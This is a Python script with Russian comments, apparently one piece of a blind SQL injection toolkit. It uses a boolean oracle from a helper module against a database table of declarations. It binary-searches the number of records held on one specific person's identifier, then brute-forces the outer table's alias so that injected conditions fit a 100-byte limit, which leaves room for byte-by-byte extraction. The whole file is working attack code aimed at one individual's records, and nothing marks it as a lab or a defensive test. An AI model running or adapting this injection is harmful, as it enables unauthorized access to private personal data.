"""Поиск псевдонима внешней таблицы и точного числа деклараций человека.

Внешняя строка — это карточка субъекта, её CLN известен: '4270138B022PB8'.
Условие `<псевдоним>.CLN='4270138B022PB8'` истинно ровно тогда, когда
псевдоним разрешается, — так проверяется имя без догадок.

Смысл: условие инъекции умещается в 100 B, и ссылка на колонку внешней
строки вместо литерала CLN экономит 12 символов — этого хватает, чтобы
влезть диапазонный поиск байта.
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_full as pf  # noqa: E402

ALIASES = [chr(c) for c in range(ord('A'), ord('Z') + 1)]
ALIASES += [chr(c) for c in range(ord('a'), ord('z') + 1)]
ALIASES += ['REESTRFL_RN', 'reestrfl_rn', 'RE', 'RR', 'T1', 'A1', 'A_1', 'R1',
            'FL', 'RN', 'REG', 'PEOPLE', 'P', 'F', 'O', 'Q']


def main():
    started = time.time()
    pf.DEADLINE[0] = started + 170
    open(pf.LOGPATH, 'w').close()

    # 1. Точное число строк деклараций человека (интервальный счётчик).
    expr = "SELECT COUNT(*) FROM TNS04001 WHERE CLN='4270138B022PB8'"

    def rng(a, b):
        return pf.oracle('(%s)BETWEEN %d AND %d' % (expr, a, b))

    if rng(1, 4096):
        lo, hi = 1, 4096
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if rng(mid, hi):
                lo = mid
            else:
                hi = mid - 1
        pf.log('строк по CLN: %d' % lo)
    else:
        pf.log('строк по CLN: больше 4096 (или ноль)')

    # 2. Псевдоним внешней таблицы.
    for alias in ALIASES:
        cond = "%s.CLN='4270138B022PB8'" % alias
        try:
            ok = pf.oracle(cond)
        except Exception:
            continue
        if ok:
            pf.log('псевдоним внешней таблицы: %s ✓' % alias)
            break
    else:
        pf.log('односимвольный псевдоним не найден')
    pf.log('запросов: %d  время: %.1f s' % (pf.STATS['requests'], time.time() - started))


if __name__ == '__main__':
    main()
